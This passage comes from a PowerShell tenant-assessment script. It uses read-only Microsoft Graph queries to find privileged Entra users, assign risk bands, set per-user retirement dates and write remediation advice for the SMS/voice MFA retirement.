    #     exist in every tenant, so a failure here is never "this tenant has no PIM".
    try {
        $assignments = Get-GraphCollection -Uri "$script:GraphBase/roleManagement/directory/roleAssignments?`$select=principalId,roleDefinitionId&`$top=999"
        foreach ($assignment in $assignments) {
            $principalId = [string](Get-PropertyValue $assignment 'principalId')
            # A record with no principal is malformed rather than empty. Counting it as
            # nothing would quietly drop a real assignment, so it is a gap.
            if ([string]::IsNullOrWhiteSpace($principalId)) {
                $gaps.Add('A directory role assignment was returned with no principalId and could not be attributed')
                continue
            }
            # GUIDs compared case-insensitively: Graph returns them lower-case, but nothing
            # promises it, and a miss here moves a Global Administrator's date earlier.
            $isGlobalAdmin = [string](Get-PropertyValue $assignment 'roleDefinitionId') -eq $script:GlobalAdminRoleId
            if ($EnabledUserIndex.ContainsKey($principalId)) {
                & $noteSource $principalId 'Active role'
                if ($isGlobalAdmin) { [void]$globalAdmins.Add($principalId) }
            }
            else { & $expandGroup $principalId 'Active role via group' $isGlobalAdmin }
        }
    }
    catch {
        $gaps.Add("Active directory role assignments could not be read: $(Get-PrivilegeReadHint -ErrorRecord $_)")
    }

    # --- Active Global Administrator, including a PIM activation. roleAssignmentScheduleInstances
    #     lists what is active now, "made through assignments and activation requests, and
    #     directly through the role assignments API"
    #     (https://learn.microsoft.com/graph/api/rbacapplication-list-roleassignmentscheduleinstances),
    #     under the RoleManagement.Read.Directory already requested. Read for Global
    #     Administrator only, because the date is the only thing it decides, and a user it
    #     finds is a privileged one too ('Active role'), so the targeting exports agree with
    #     the date. Groups are expanded like any role-holding group.
    #
    #     A tenant without a PIM license cannot have an activation, so the license refusal
    #     is an answer here as it is for eligibility. Any other failure goes to the Global
    #     Administrator gaps: standing assignments above still count, activations are unknown.
    try {
        $activeGa = Get-GraphCollection -Uri "$script:GraphBase/roleManagement/directory/roleAssignmentScheduleInstances?`$filter=roleDefinitionId eq '$script:GlobalAdminRoleId'&`$select=principalId,roleDefinitionId,assignmentType,startDateTime,endDateTime"
        foreach ($instance in $activeGa) {
            $principalId = [string](Get-PropertyValue $instance 'principalId')
            if ([string]::IsNullOrWhiteSpace($principalId)) {
                $globalAdminGaps.Add('An active Global Administrator assignment was returned with no principalId and could not be attributed')
                continue
            }
            # Re-checked, not trusted, for the same reason as eligibility: an expired
            # activation must not keep somebody on the later date.
            if (-not (Test-AssignmentWindowActive -Record $instance -Now $Now)) { continue }
            # The filter is the server's; checked again so an ignored filter cannot move
            # every role holder in the tenant to the later date.
            if ([string](Get-PropertyValue $instance 'roleDefinitionId') -ne $script:GlobalAdminRoleId) { continue }

            if ($EnabledUserIndex.ContainsKey($principalId)) {
                & $noteSource $principalId 'Active role'
                [void]$globalAdmins.Add($principalId)
            }
            else { & $expandGroup $principalId 'Active role via group' $true }
        }
    }
    catch {
        if (-not (Test-PimNotLicensed -ErrorRecord $_)) {
            $globalAdminGaps.Add("Active Global Administrator assignments, including PIM activations, could not be read: $(Get-PrivilegeReadHint -ErrorRecord $_)")
        }
    }

    # --- PIM eligibility. An empty collection is a real answer: a tenant with no Entra ID
    #     P2 or Governance license holds no eligible assignments at all, because Microsoft
    #     removes them when the license lapses. Such a tenant was since seen to reject the
    #     endpoint with 400 AadPremiumLicenseRequired rather than return an empty list, and
    #     that one refusal is the same answer (Test-PimNotLicensed). Any other ERROR is a gap.
    $pimLicensed = $true
    try {
        $eligible = Get-GraphCollection -Uri "$script:GraphBase/roleManagement/directory/roleEligibilityScheduleInstances?`$select=principalId,roleDefinitionId,startDateTime,endDateTime&`$top=999"
        foreach ($instance in $eligible) {
            $principalId = [string](Get-PropertyValue $instance 'principalId')
            if ([string]::IsNullOrWhiteSpace($principalId)) {
                $gaps.Add('A PIM role eligibility was returned with no principalId and could not be attributed')
                continue
            }

            # ScheduleInstances are Graph's view of what is in force now, but the window is
            # re-checked here rather than trusted: a stale instance would make somebody
            # privileged forever, and a not-yet-started one would hold back a user who is
            # not privileged today. A missing bound means permanent, which is in force.
            if (-not (Test-AssignmentWindowActive -Record $instance -Now $Now)) { continue }

            if ($EnabledUserIndex.ContainsKey($principalId)) { & $noteSource $principalId 'PIM-eligible role' }
            else { & $expandGroup $principalId 'PIM-eligible role via group' }
        }
    }
    catch {
        if (Test-PimNotLicensed -ErrorRecord $_) { $pimLicensed = $false }
        else { $gaps.Add("PIM role eligibility could not be read: $(Get-PrivilegeReadHint -ErrorRecord $_)") }
    }

    # --- PIM for Groups. For every group found holding a role above, active or eligible:
    #     who is eligible to become its member or owner. Read per group because the endpoint
    #     requires a groupId or principalId filter, and only for role-holding groups, so a
    #     tenant with no role-assigned groups makes no call here and cannot fail here.
    #
    #     Eligible OWNERS are held back too. Whether an owner of a role-assignable group can
    #     always add themselves as a member is not something to settle by assumption on the
    #     path that decides who is safe to bulk-target, so the conservative reading is taken:
    #     reliably identifiable, one activation from control of a role-holding group, out.
    #
    #     A worklist rather than a loop, because an eligible principal can itself be a group,
    #     whose own members and eligibilities then matter in turn. $roleGroups stops a cycle.
    while ($groupQueue.Count -gt 0) {
        $groupId = $groupQueue.Dequeue()

        # Standing owners of a group that holds a directory role. Ownership is NOT a role
        # assignment and is never described as one; it is a conservative campaign exclusion.
        # An owner can manage that group's membership, which for a role-holding group is a
        # short path to the role, and this first campaign would rather leave such accounts to
        # the hand-worked track than bulk-target one by accident. Owners of unrelated groups
        # are never read. GroupMember.Read.All, already requested, is the least-privileged
        # permission Microsoft documents for this read. No $select: on this endpoint any
        # query parameter but $expand needs advanced-query headers.
        if ($roleHoldingGroups.Contains($groupId)) {
            try {
                $owners = Get-GraphCollection -Uri "$script:GraphBase/groups/$([uri]::EscapeDataString($groupId))/owners"
                foreach ($owner in $owners) {
                    $ownerId = [string](Get-PropertyValue $owner 'id')
                    if ([string]::IsNullOrWhiteSpace($ownerId)) {
                        $gaps.Add("An owner of role-holding group $groupId was returned with no id and could not be attributed")
                        continue
                    }
                    # A service principal, a disabled user or a deleted object owns nothing
                    # any export could name, so only this run's enabled users are recorded.
                    if ($EnabledUserIndex.ContainsKey($ownerId)) { & $noteSource $ownerId 'RoleHoldingGroupOwner' }
                }
            }
            catch {
                # Including a 404: the group answered a moment ago, so its owners going
                # missing is a failed read, not an empty one.
                $hint = Get-PrivilegeReadHint -ErrorRecord $_ -Scope 'GroupMember.Read.All' `
                    -RoleNote 'Global Reader can read group owners'
                $gaps.Add("Owners of role-holding group $groupId could not be read: $hint")
            }
        }

        try {
            $instances = Get-GraphCollection -Uri "$script:GraphBase/identityGovernance/privilegedAccess/group/eligibilityScheduleInstances?`$filter=groupId eq '$([uri]::EscapeDataString($groupId))'"
            foreach ($instance in $instances) {
                $principalId = [string](Get-PropertyValue $instance 'principalId')
                if ([string]::IsNullOrWhiteSpace($principalId)) {
                    $gaps.Add("A PIM for Groups eligibility on group $groupId was returned with no principalId and could not be attributed")
                    continue
                }
                if (-not (Test-AssignmentWindowActive -Record $instance -Now $Now)) { continue }

                $access = [string](Get-PropertyValue $instance 'accessId')
                $label = if ($access -eq 'owner') { 'PIM for Groups eligible owner of role-holding group' } else { 'PIM for Groups eligible member of role-holding group' }

                if ($EnabledUserIndex.ContainsKey($principalId)) { & $noteSource $principalId $label }
                else { & $expandGroup $principalId $label }
            }
        }
        catch {
            $hint = Get-PrivilegeReadHint -ErrorRecord $_ -Scope 'PrivilegedEligibilitySchedule.Read.AzureADGroup' `
                -RoleNote 'For role-assignable groups Microsoft requires Global Reader or Privileged Role Administrator; Security Reader alone is refused'
            $gaps.Add("PIM for Groups eligibility for role-holding group $groupId could not be read: $hint")
        }
    }

    return [PSCustomObject]@{
        UserIds  = $privileged
        Sources  = $sources
        Count    = $privileged.Count
        # The gate. False means the actionable exports are withheld rather than published
        # with a population nobody can vouch for.
        Complete = ($gaps.Count -eq 0)
        Gaps     = @($gaps)
        # Stated on every run, complete or not, because it changes what "nonprivileged"
        # means in a filename.
        # False when Graph answered that the tenant has no PIM license. The note says so,
        # because "no PIM-eligible roles" reads differently when PIM cannot be in use.
        PimLicensed = $pimLicensed
        # Enabled users with Global Administrator active at $Now, standing or activated.
        GlobalAdminUserIds = $globalAdmins
        # Whether that set can be vouched for. Any privilege gap counts too: a role-holding
        # group whose members could not be read may be the Global Administrator group.
        GlobalAdminComplete = ($gaps.Count -eq 0 -and $globalAdminGaps.Count -eq 0)
        GlobalAdminGaps = @($globalAdminGaps)
        CoverageNote = 'Held back: directory roles held directly or through a group, active or PIM-eligible; PIM for Groups eligibility (member or owner) on any group holding a role; and, as a conservative campaign exclusion rather than a role assignment, standing owners of a group that holds an active or PIM-eligible role. Not covered: privilege outside Microsoft Entra directory roles, such as Azure RBAC and app roles.' +
            $(if (-not $pimLicensed) { ' This tenant is not licensed for PIM (Graph answered AadPremiumLicenseRequired), and Microsoft removes eligible role assignments when that license lapses, so no PIM-eligible role was there to hold back.' } else { '' })
    }
}

function Test-AssignmentWindowActive {
    # Whether a role assignment or eligibility record is in force at $Now.
    #
    # Separate and parameterised because the three shapes Graph returns here all mean
    # different things and two of them are easy to get backwards: an absent endDateTime is
    # a permanent assignment, not an expired one, and an absent startDateTime is in force
    # now, not pending. Getting either wrong silently changes who counts as privileged.
    param(
        [Parameter(Mandatory)][AllowNull()]$Record,
        [Parameter(Mandatory)][datetime]$Now
    )

    $parse = {
        param($Value)
        if ($null -eq $Value -or ($Value -is [string] -and [string]::IsNullOrWhiteSpace($Value))) { return $null }
        if ($Value -is [datetime]) { return ([datetime]$Value).ToUniversalTime() }
        $parsed = [datetime]::MinValue
        # Round-trip and universal styles, so an offset in the string is honoured rather
        # than reinterpreted as local time -- the trap [datetime]'...Z' falls into.
        if ([datetime]::TryParse([string]$Value, [cultureinfo]::InvariantCulture,
                [System.Globalization.DateTimeStyles]::AdjustToUniversal -bor [System.Globalization.DateTimeStyles]::AssumeUniversal,
                [ref]$parsed)) {
            return $parsed
        }
        return $null
    }

    $start = & $parse (Get-PropertyValue $Record 'startDateTime')
    $end = & $parse (Get-PropertyValue $Record 'endDateTime')
    $nowUtc = $Now.ToUniversalTime()

    if ($null -ne $start -and $start -gt $nowUtc) { return $false }
    if ($null -ne $end -and $end -le $nowUtc) { return $false }
    return $true
}

function Get-RiskAssessment {
    # Ordering is deliberate: the most specific and most damaging combination is evaluated first.
    # "Passwordless capable" is the mitigating control, since it is the only method class that
    # survives the February 1, 2027 retirement without a customer-managed telecom provider.
    param(
        [bool]$InPolicyScope,
        [bool]$HasPhoneMethodRegistered,
        [bool]$IsPasswordlessCapable,
        [bool]$IsAdmin,
        [string]$UserType,

        # Legacy per-user MFA state, when -IncludeLegacyPerUserMfa read it. Empty means it
        # was not read, which is the historical behavior and still the default.
        #
        # A user enabled or enforced there is in scope for the retirement whatever the
        # modern policy says, so this counts as scope. Without it the tenant's real
        # exposure sits in Moderate looking like stale registrations, and the operator is
        # told to go and check a portal by hand.
        [string]$PerUserMfaState = ''
    )

    $legacyMfaInForce = $PerUserMfaState -in @('enabled', 'enforced')
    $legacyMfaConfirmedOff = $PerUserMfaState -eq 'disabled'
    $inScope = $InPolicyScope -or $legacyMfaInForce

    # Which scope caught the user changes the remediation, so the reason has to say. A
    # modern-policy user is a campaign target; a legacy per-user MFA user has to be moved
    # onto the modern policy first, because the campaign will not reach them where they are.
    $via = if ($InPolicyScope -and $legacyMfaInForce) { 'SMS/voice policy and legacy per-user MFA' }
    elseif ($InPolicyScope) { 'SMS/voice policy' }
    else { "legacy per-user MFA ($PerUserMfaState)" }

    if ($inScope -and $HasPhoneMethodRegistered -and -not $IsPasswordlessCapable) {
        if ($IsAdmin) { return @('Critical', "Privileged user is in scope via $via, has a phone method registered, and is not passwordless-capable.") }
        if ($UserType -eq 'Guest') { return @('High', "Guest is in scope via $via, has a phone method registered, and lacks a reported passwordless method; validate B2B passkey readiness.") }
        return @('High', "User is in scope via $via, has a phone method registered, and is not passwordless-capable.")
    }
    if ($inScope -and -not $IsPasswordlessCapable) {
        return @('High', "User is in scope via $via and is not passwordless-capable.")
    }
    if ($HasPhoneMethodRegistered -and -not $IsPasswordlessCapable) {
        # Moderate exists to say "there may be legacy per-user MFA here, go and look". Once
        # the run has actually looked and found none, saying it again sends a technician to
        # a portal to confirm something already confirmed.
        if ($legacyMfaConfirmedOff) {
            return @('Moderate', 'Phone method is registered outside every resolved scope, and legacy per-user MFA is disabled for this user; treat as a stale registration.')
        }
        return @('Moderate', 'Phone method is registered outside resolved modern policy scope; validate legacy per-user MFA exposure.')
    }
    if ($inScope -and $IsPasswordlessCapable) {
        return @('Low', "User is in scope via $via but already reports a policy-allowed passwordless method.")
    }
    if ($HasPhoneMethodRegistered -and $IsPasswordlessCapable) {
        return @('Low', 'Phone method remains registered, but user reports a policy-allowed passwordless method.')
    }
    return @('Informational', 'No resolved SMS/voice migration exposure.')
}

function Test-ExternalUser {
    # Whether a user authenticates with credentials homed outside this tenant, which is what
    # Microsoft means by an external user when it gives them until 2027-07-01. Not userType:
    # Microsoft states the two are independent -- a B2B member is external, an internal
    # guest is not, and internal guests stay on 2027-02-01
    # (https://learn.microsoft.com/entra/identity/authentication/concept-sms-voice-retirement-faq).
    #
    # Two signals, from "Understand and manage the properties of B2B guest users"
    # (https://learn.microsoft.com/entra/external-id/user-properties) and the objectIdentity
    # resource (https://learn.microsoft.com/graph/api/resources/objectidentity):
    #
    #   * An identity whose signInType is 'federated': credentials issued by somebody else
    #     (ExternalAzureAD, a Microsoft account, google.com, mail one-time passcode, a SAML
    #     issuer). A local account's identities carry the tenant's own domain under
    #     'userPrincipalName', 'emailAddress' or 'userName' instead. The signInType is used
    #     rather than the issuer string because Learn names the issuer two ways for an
    #     Entra guest (ExternalAzureAD, or the guest's own domain), and either way the
    #     identity is federated.
    #   * externalUserState set at all. Before an invitation is redeemed the identities
    #     still show the host's domain, so without this a pending B2B invitee would read as
    #     internal. Learn: 'PendingAcceptance' or 'Accepted' for invited users, null for
    #     everyone else.
    #
    # Everything else is internal -- including a user whose identities did not come back.
    # That is the conservative direction: it gives the earlier date, so an unread property
    # can make a deadline look closer than it is, never further away.
    param([Parameter(Mandatory)][AllowNull()]$User)

    if ($null -eq $User) { return $false }
    if (-not [string]::IsNullOrWhiteSpace([string](Get-PropertyValue $User 'externalUserState'))) { return $true }
    foreach ($identity in @(Get-PropertyValue $User 'identities')) {
        if ($null -eq $identity) { continue }
        if ([string](Get-PropertyValue $identity 'signInType') -eq 'federated') { return $true }
    }
    return $false
}

function Get-UserRetirementDate {
    # The date Microsoft's blocking prompt applies to one user, as RetirementDate spells it.
    # Active Global Administrators and external users have until 2027-07-01; everyone else
    # 2027-02-01. When the Global Administrator read was incomplete only external users
    # get the later date: a deadline shown too early costs a technician a day of work, one
    # shown too late costs a user their sign-in.
    param(
        [Parameter(Mandatory)][bool]$IsExternal,
        [Parameter(Mandatory)][bool]$IsActiveGlobalAdmin,
        [Parameter(Mandatory)][bool]$GlobalAdminComplete
    )

    #
    # Literal dates rather than the script-scope constants: this function is lifted into
    # tests and the sample generator, which do not run the script's top level.
    if ($IsExternal) { return '2027-07-01' }
    if ($IsActiveGlobalAdmin -and $GlobalAdminComplete) { return '2027-07-01' }
    return '2027-02-01'
}

function Test-UpnExcluded {
    # Whether a UPN matches any operator-supplied exclusion pattern.
    #
    # Case-insensitive, because UPNs are. Matched anywhere in the string rather than
    # anchored, so '^svc-' anchors deliberately and 'svc-' catches the same accounts
    # wherever the prefix sits; anchoring is left to the operator writing the pattern.
    param(
        [Parameter(Mandatory)][AllowEmptyString()][AllowNull()][string]$UserPrincipalName,
        [AllowNull()][AllowEmptyCollection()][string[]]$Pattern
    )

    if (-not $Pattern -or $Pattern.Count -eq 0) { return $false }
    if ([string]::IsNullOrWhiteSpace($UserPrincipalName)) { return $false }

    foreach ($candidate in $Pattern) {
        if ([string]::IsNullOrWhiteSpace($candidate)) { continue }
        if ($UserPrincipalName -match $candidate) { return $true }
    }
    return $false
}

function Test-OnlyPhoneBasedMfa {
    # Microsoft's criterion for the 2027-02-01 blocking prompt: the user's only available
    # MFA method is SMS or voice. This is narrower than "not passwordless-capable", which
    # also sweeps up everyone holding Microsoft Authenticator push -- a method that is not
    # being retired and whose holders are not stopped at sign-in.
    #
    # Getting this wrong in the lenient direction costs somebody their Monday morning, so
    # a method this function does not recognize counts as not surviving.
    param(
        # Null as well as empty: a user with no registration-report row has no methods, and
        # that is an ordinary case rather than a caller error.
        [Parameter(Mandatory)][AllowNull()][AllowEmptyCollection()][string[]]$MethodsRegistered,
        [Parameter(Mandatory)][string[]]$PhoneMethods,
        [Parameter(Mandatory)][string[]]$SurvivingMfaMethods
    )

    if ($null -eq $MethodsRegistered) { return $false }

    $phone = @($MethodsRegistered | Where-Object { $_ -in $PhoneMethods })
    if ($phone.Count -eq 0) { return $false }

    $surviving = @($MethodsRegistered | Where-Object { $_ -in $SurvivingMfaMethods })
    return ($surviving.Count -eq 0)
}

function Get-SurvivingMfaMethodList {
    # Which of a user's registered methods both survive the retirement and satisfy MFA on
    # their own ($survivingMfaMethods), as a sorted, semicolon-joined string, or empty when
    # none do. It answers "who has MFA beyond SMS and voice" per user, in the same shape as
    # PasskeyMethods: blank means none, and passkeys appear here too because they survive.
    #
    # Email, security questions and a Temporary Access Pass are left out: they survive but
    # do not satisfy MFA alone, so listing them would make a phone-only user look covered.
    # An unrecognized method is left out for the same reason it is everywhere else: an
    # unknown spelling must make a user look more exposed, never less.
    param(
        [Parameter(Mandatory)][AllowNull()][AllowEmptyCollection()][string[]]$MethodsRegistered,
        [Parameter(Mandatory)][string[]]$SurvivingMfaMethods
    )

    if ($null -eq $MethodsRegistered) { return '' }

    $found = @($MethodsRegistered | Where-Object { $_ -in $SurvivingMfaMethods } | Sort-Object -Unique)
    if ($found.Count -eq 0) { return '' }
    return ($found -join '; ')
}

# The two MFA coverage files. Both are read by somebody deciding whom to contact, so the
# columns lead with what that person needs and stop before anything they would not use.
$script:MfaSatisfiedColumns = @(
    'DisplayName', 'UserPrincipalName', 'UserType', 'ExternalUser', 'IsAdmin',
    'SurvivingMfaMethods', 'PasskeyMethods', 'PhoneMethodsRegistered', 'DaysSinceLastSignIn', 'UserId'
)
$script:MfaNeedsSetupColumns = @(
    'Gap', 'RegisterThis', 'DisplayName', 'UserPrincipalName', 'UserType', 'ExternalUser', 'IsAdmin',
    'PrivilegeSource', 'BlockedAtRetirement', 'RetirementDate', 'AllMethodsRegistered', 'DaysSinceLastSignIn', 'UserId'
)

function Get-MfaCoverage {
    # Splits every enabled user into the three answers to "who can satisfy MFA once SMS and
    # voice are retired": a surviving method is registered, none is, or the registration
    # report has no row so nobody knows. The summary counts and the two files are both taken
    # from what this returns, so a count quoted from the console is the row count of the file.
    #
    # Unknown users go in neither file. Putting them in NeedsSetup would tell an account
    # manager to chase somebody who may be fine; leaving them out silently would let the two
    # files read as the whole tenant. They are returned as a count, and the console says so.
    #
    # Registration only. Nothing here says the method is used, so neither file is "ready".
    param([Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Rows)

    $satisfied = [System.Collections.Generic.List[object]]::new()
    $needsSetup = [System.Collections.Generic.List[object]]::new()
    $unknown = 0

    foreach ($row in $Rows) {
        $all = [string](Get-PropertyValue $row 'AllMethodsRegistered')
        if ($all -eq $script:NoReportRowMarker) { $unknown++; continue }

        $external = Test-RowFlag (Get-PropertyValue $row 'ExternalUser')
        $admin = Test-RowFlag (Get-PropertyValue $row 'IsAdmin')
        $surviving = [string](Get-PropertyValue $row 'SurvivingMfaMethods')

        if ($surviving) {
            $satisfied.Add([PSCustomObject][ordered]@{
                    DisplayName            = Get-PropertyValue $row 'DisplayName'
                    UserPrincipalName      = Get-PropertyValue $row 'UserPrincipalName'
                    UserType               = Get-PropertyValue $row 'UserType'
                    ExternalUser           = $external
                    IsAdmin                = $admin
                    SurvivingMfaMethods    = $surviving
                    PasskeyMethods         = Get-PropertyValue $row 'PasskeyMethods'
                    PhoneMethodsRegistered = Get-PropertyValue $row 'PhoneMethodsRegistered'
                    DaysSinceLastSignIn    = Get-PropertyValue $row 'DaysSinceLastSignIn'
                    UserId                 = Get-PropertyValue $row 'UserId'
                })
            continue
        }

        # Why they cannot satisfy MFA, in the words an account manager can repeat. Three
        # different conversations: losing the phone, never having had anything, and holding
        # only methods (email, a temporary access pass) that do not count on their own.
        $phone = [string](Get-PropertyValue $row 'PhoneMethodsRegistered')
        $retirementDate = [string](Get-PropertyValue $row 'RetirementDate')
        $gap = if ($phone) {
            if ($retirementDate) { "SMS or voice is their only MFA method; it is retired for them on $retirementDate" } else { 'SMS or voice is their only MFA method' }
        }
        elseif ([string]::IsNullOrWhiteSpace($all)) { 'No MFA method registered' }
        else { 'No method that satisfies MFA on its own' }

        # External first, privileged second: a passkey cannot be registered for an external
        # user in this tenant (Learn, passkey known issues), so the privileged instruction
        # would be one they cannot follow. The same order every other external surface uses.
        $privilegeSource = [string](Get-PropertyValue $row 'PrivilegeSource')
        $privileged = $admin -or ($privilegeSource -and $privilegeSource -ne '(not determined)')
        $registerThis = if ($external) {
            'Microsoft Authenticator or another surviving method in this tenant, or trust MFA from their home tenant (a passkey could not be registered for external users here when assessed)'
        }
        elseif ($privileged) { 'A FIDO2 security key or platform passkey, set up with the user directly' }
        else { 'A passkey or Microsoft Authenticator' }

        $needsSetup.Add([PSCustomObject][ordered]@{
                Gap                  = $gap
                RegisterThis         = $registerThis
                DisplayName          = Get-PropertyValue $row 'DisplayName'
                UserPrincipalName    = Get-PropertyValue $row 'UserPrincipalName'
                UserType             = Get-PropertyValue $row 'UserType'
                ExternalUser         = $external
                IsAdmin              = $admin
                PrivilegeSource      = $privilegeSource
                BlockedAtRetirement  = Test-RowFlag (Get-PropertyValue $row 'BlockedAtRetirement')
                RetirementDate       = $retirementDate
                AllMethodsRegistered = $all
                DaysSinceLastSignIn  = Get-PropertyValue $row 'DaysSinceLastSignIn'
                UserId               = Get-PropertyValue $row 'UserId'
            })
    }

    return [PSCustomObject]@{
        Satisfied  = $satisfied.ToArray()
        NeedsSetup = $needsSetup.ToArray()
        Unknown    = $unknown
    }
}

function Get-PasskeyMethodList {
    # Which of a user's registered methods are passkeys, as a sorted, semicolon-joined
    # string, or empty when none are. Empty rather than 'None' so a reader can filter the
    # column on blank in Excel and so the cell stays quiet in a file that is mostly quiet
    # -- the same convention PhoneMethodsRegistered already uses.
    #
    # A separate function rather than an inline Where-Object because the set it filters on
    # is a documented classification of Microsoft's enum, not an implementation detail, and
    # a test that pins the classification has to be able to call it.
    param(
        # Null as well as empty, for the same reason as Test-OnlyPhoneBasedMfa: a user with
        # no registration-report row has no methods, which is data rather than a bug.
        [Parameter(Mandatory)][AllowNull()][AllowEmptyCollection()][string[]]$MethodsRegistered,
        [Parameter(Mandatory)][string[]]$PasskeyMethods
    )

    if ($null -eq $MethodsRegistered) { return '' }

    # Sorted so two runs over the same user produce the same cell regardless of the order
    # Graph happened to return the methods in, which keeps
    # Compare-EntraSmsVoiceAssessment from reporting a change where nothing changed.
    $found = @($MethodsRegistered | Where-Object { $_ -in $PasskeyMethods } | Sort-Object -Unique)
    if ($found.Count -eq 0) { return '' }
    return ($found -join '; ')
}

function Get-PreferredAuthenticationMethod {
    # The method Entra actually prompts a user with by default at sign-in -- a different
    # question from what they have registered. A user can hold Authenticator push and
    # still not be blocked on 2027-02-01, but if SMS is what they are used to seeing at
    # the sign-in prompt, that prompt disappears on the retirement date with no warning,
    # and the support call that follows looks nothing like the lockouts this tool tracks.
    #
    # Graph carries two different fields for this, and only one applies at a time:
    #   - isSystemPreferredAuthenticationMethodEnabled true: Entra recalculates the
    #     strongest registered method live, in systemPreferredAuthenticationMethods. This
    #     cannot get stuck on SMS once a better method exists.
    #   - Otherwise: the user's own fixed choice, userPreferredMethodForSecondaryAuthentication.
    #     Nothing recalculates this automatically -- someone who registered Authenticator
    #     last year can still default to a text message today.
    param($Registration)

    if (-not $Registration) { return $script:NoReportRowMarker }

    if ([bool](Get-PropertyValue $Registration 'isSystemPreferredAuthenticationMethodEnabled')) {
        $preferred = @(Get-PropertyValue $Registration 'systemPreferredAuthenticationMethods')
        if ($preferred.Count -gt 0 -and $preferred[0]) { return [string]$preferred[0] }
        return 'none'
    }

    $chosen = Get-PropertyValue $Registration 'userPreferredMethodForSecondaryAuthentication'
    if ($chosen) { return [string]$chosen } else { return 'none' }
}

function Test-PreferredMethodIsPhone {
    # The four userDefaultAuthenticationMethod values that deliver over Microsoft-provided
    # telephony, out of the seven in $script:PreferredMethodValues.
    param([string]$Raw)
    return [bool]($Raw -and ($Raw -in @(
                'sms', 'voiceMobile', 'voiceAlternateMobile', 'voiceOffice'
                # Older StrongAuthenticationMethod spellings for the same four. Seen in a
                # live tenant alongside PhoneAppNotification, so they are not hypothetical.
                'OneWaySMS', 'TwoWayVoiceMobile', 'TwoWayVoiceAlternateMobile', 'TwoWayVoiceOffice'
            )))
}

function Get-RemediationStep {
    # The single source of the per-user next step. It reaches the CSV as the NextStep
    # column, the HTML report under each row's reason, and the opening line of every
    # ticket description, so the three deliverables cannot drift into recommending
    # different things for the same person.
    #
    # One sentence or two, imperative, specific to what this user actually has. A row
    # that says "High" and stops makes the reader work out the action themselves, which
    # is the part they are paying for and the part most likely to be got wrong.
    #
    # Policy scope, passwordless capability, and privilege are deliberately not parameters:
    # the risk band is already derived from all three, so taking them again would let a
    # caller pass a combination the band contradicts.
    param(
        [Parameter(Mandatory)][string]$Risk,
        [bool]$HasPhoneMethodRegistered,
        [string]$UserType,
        [string]$PhoneMethodsRegistered,

        # See Get-RiskAssessment. Empty means the legacy state was not read.
        [string]$PerUserMfaState = '',

        # Not part of the band, so not the contradiction the note above guards against.
        # It changes which method the Moderate advice tells somebody to confirm: a passkey
        # cannot be registered for an external user in this tenant, so "confirm a
        # phishing-resistant method" sends the technician looking for something that
        # cannot be there. Critical and High external rows take their advice from
        # Get-RetirementWording instead and never reach this function in a live run.
        [switch]$ExternalUser,

        # The clock this advice is written against, so a report is internally consistent:
        # the countdown tiles key off the assessment time, and the steps beneath them have
        # to key off the same instant or one document can say both "15 days until
        # auto-enablement" and "they were auto-enabled already". In a live run this is the
        # assessment start; it is a parameter so a regenerated sample, or a report rebuilt
        # from an old export, describes the world as it was when the data was taken.
        [datetime]$Now = (Get-Date)
    )

    # Named so the instruction says which registration to remove, not "the phone method".
    $methods = if ([string]::IsNullOrWhiteSpace($PhoneMethodsRegistered)) { 'the phone method' } else { $PhoneMethodsRegistered }

    # A user held in legacy per-user MFA needs one step before anything else works: the
    # modern registration campaign does not reach them, so a passkey push aimed at them
    # lands nowhere and the run after this one reports the same user unchanged.
    $legacyPrefix = if ($PerUserMfaState -in @('enabled', 'enforced')) {
        "This user is $PerUserMfaState in legacy per-user MFA. Convert them to the modern authentication methods policy first, or the registration campaign will not reach them. Then: "
    } else { '' }

    # Every sequence below registers the surviving method before removing the phone
    # method. The other order creates the lockout the whole exercise exists to prevent.
    switch ($Risk) {
        'Critical' {
            return $legacyPrefix + "Contact the user and schedule a session; do not leave a privileged account to a self-service nudge. Register a FIDO2 security key or platform passkey, confirm with a real test sign-in, then remove $methods. Check that the account recovery path does not also depend on a phone number, and if this is an emergency-access account, confirm at least one break-glass account uses a method outside the retirement scope."
        }
        'High' {
            if ($UserType -eq 'Guest') {
                return $legacyPrefix + "Include in the passkey registration campaign, but confirm this guest can register before committing to a date: B2B and internal guest passkey support follows a separate Microsoft timeline. Leave $methods in place until a surviving method is confirmed working."
            }
            if ($HasPhoneMethodRegistered) {
                return $legacyPrefix + "Include in the passkey registration campaign. Direct the user to register a passkey or Microsoft Authenticator for their device type, confirm the registration landed, then remove $methods."
            }
            return $legacyPrefix + $(if ($Now -lt [datetime]'2026-09-01') { 'Include in the passkey registration campaign. The user is in scope with no passwordless method, so they will be auto-enabled and nudged on 2026-09-01 whether or not you act first.' } else { 'Include in the passkey registration campaign. The user is in scope with no passwordless method, so they were auto-enabled on 2026-09-01 and are already being nudged to register at sign-in.' })
        }
        'Moderate' {
            $confirmMethod = if (-not $ExternalUser) { 'a phishing-resistant method' }
            else {
                $passkeyState = if ($Now -lt [datetime]'2027-07-01') { 'cannot be registered for external users in this tenant yet' } else { 'could not be registered for external users in this tenant when assessed' }
                "Microsoft Authenticator or another surviving method in this tenant, or MFA trusted from their home tenant in cross-tenant access settings if their organization uses Microsoft Entra (this is an external user: a passkey $passkeyState, https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues)"
            }
            # Two different instructions, because the run may already have answered the
            # question this band exists to raise. Sending somebody to a portal to confirm
            # something the tool confirmed is how a checked tenant still costs an afternoon.
            if ($PerUserMfaState -eq 'disabled') {
                return "No legacy per-user MFA exposure: this run read the per-user MFA state and it is disabled, so the phone registration is stale rather than a live sign-in path. Confirm $confirmMethod, then remove $methods."
            }
            # Three different reasons the state is unknown, and they need different
            # instructions. Telling somebody to drop a switch they did not set sends them
            # to re-run a command that will fail exactly the same way, and buries the real
            # cause -- Graph refused the read for this specific user.
            $checkStep = "Check this user in the legacy per-user MFA service settings. If they are enabled for SMS or voice there, convert them to the modern authentication methods policy so the exposure becomes measurable, then remediate as High. If the registration is simply stale, confirm $confirmMethod, then remove $methods."
            if ($PerUserMfaState -eq $script:PerUserMfaUnreadable) {
                return "$checkStep This run tried to read that state and Graph would not answer for this user, so it has to be confirmed by hand rather than re-run."
            }
            # Empty as well as the marker: the parameter documents empty as "not read", and
            # a caller that leaves it off means the same thing as the run that skipped it.
            if ([string]::IsNullOrWhiteSpace($PerUserMfaState) -or $PerUserMfaState -eq $script:PerUserMfaNotChecked) {
                return "$checkStep This run did not read that state; drop -SkipLegacyPerUserMfa to have it answered automatically."
            }
            return $checkStep
        }
        'Low' {
